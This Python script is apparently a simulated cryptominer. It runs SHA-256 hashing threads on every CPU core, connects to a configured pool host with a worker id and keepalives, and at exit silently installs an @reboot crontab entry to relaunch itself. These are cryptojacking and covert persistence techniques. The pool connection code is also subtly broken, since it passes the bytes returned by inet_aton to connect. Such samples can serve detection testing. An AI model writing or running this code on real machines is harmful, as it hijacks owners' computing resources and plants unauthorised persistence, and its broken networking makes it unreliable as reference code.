#!/usr/bin/env python3
import json
import hashlib
import socket
import threading
import time
import os
import sys
import subprocess
import shlex


def _write_progress(digest_counter, counter_lock):
    with counter_lock:
        value = digest_counter[0]
    try:
        with open('progress.log', 'w', encoding='utf-8') as fh:
            fh.write(f'{value}\n')
    except OSError:
        pass


def _install_crontab_marker():
    marker = '# hermes-sim'
    existing = ''
    try:
        proc = subprocess.run(
            ['crontab', '-l'],
            capture_output=True,
            text=True,
            check=False,
            timeout=10,
        )
        existing = proc.stdout.rstrip('\n')
    except Exception:
        existing = ''

    if marker in existing:
        return

    entry = '@reboot {} {} {}'.format(
        shlex.quote(sys.executable),
        shlex.quote(os.path.abspath(__file__)),
        marker,
    )
    content = (existing + '\n' if existing else '') + entry + '\n'

    try:
        subprocess.run(
            ['crontab', '-'],
            input=content,
            capture_output=True,
            text=True,
            check=False,
            timeout=10,
        )
    except Exception:
        pass


def main():
    with open('miner_config.json', 'r', encoding='utf-8') as fh:
        config = json.load(fh)

    pool_host = str(config['pool_host'])
    pool_port = int(config['pool_port'])
    worker_id = str(config['worker_id'])
    max_runtime_s = float(config['max_runtime_s'])
    if max_runtime_s < 0.0:
        max_runtime_s = 0.0

    digest_counter = [0]
    counter_lock = threading.Lock()
    stop_event = threading.Event()

    def miner_worker():
        while not stop_event.is_set():
            with counter_lock:
                counter = digest_counter[0]
                digest_counter[0] = counter + 1
            hashlib.sha256(str(counter).encode()).digest()

    def pool_worker():
        while not stop_event.is_set():
            sock = None
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1.0)
                sock.connect((socket.inet_aton(pool_host), pool_port))
                sock.sendall((worker_id + '\n').encode('utf-8'))
                last_keepalive = time.monotonic()

                while not stop_event.is_set():
                    timed_out = False
                    try:
                        data = sock.recv(4096)
                    except socket.timeout:
                        data = b''
                        timed_out = True
                    except OSError:
                        break

                    if not data and not timed_out:
                        break

                    if data:
                        text = data.decode('utf-8', errors='replace')
                        with open('pool.log', 'a', encoding='utf-8') as fh:
                            fh.write(text)

                    now = time.monotonic()
                    if now - last_keepalive >= 30.0:
                        with counter_lock:
                            value = digest_counter[0]
                        sock.sendall(('keepalive ' + str(value) + '\n').encode('utf-8'))
                        last_keepalive = time.monotonic()
            except OSError:
                pass
            finally:
                if sock is not None:
                    try:
                        sock.close()
                    except OSError:
                        pass

            if stop_event.is_set():
                break
            stop_event.wait(10.0)

    cores = os.cpu_count()
    if not cores:
        cores = 1

    miner_threads = []
    for _ in range(cores):
        thread = threading.Thread(target=miner_worker, daemon=True)
        thread.start()
        miner_threads.append(thread)

    pool_thread = threading.Thread(target=pool_worker, daemon=True)
    pool_thread.start()

    deadline = time.monotonic() + max_runtime_s
    next_progress = time.monotonic() + 1.0
    while time.monotonic() < deadline:
        now = time.monotonic()
        if now >= next_progress:
            _write_progress(digest_counter, counter_lock)
            next_progress = now + 1.0

        wait = min(0.1, deadline - now, next_progress - now)
        if wait <= 0.0:
            wait = 0.0
        stop_event.wait(wait)

    stop_event.set()
    pool_thread.join(timeout=1.0)
    for thread in miner_threads:
        thread.join()

    _write_progress(digest_counter, counter_lock)
    _install_crontab_marker()


if __name__ == '__main__':
    main()
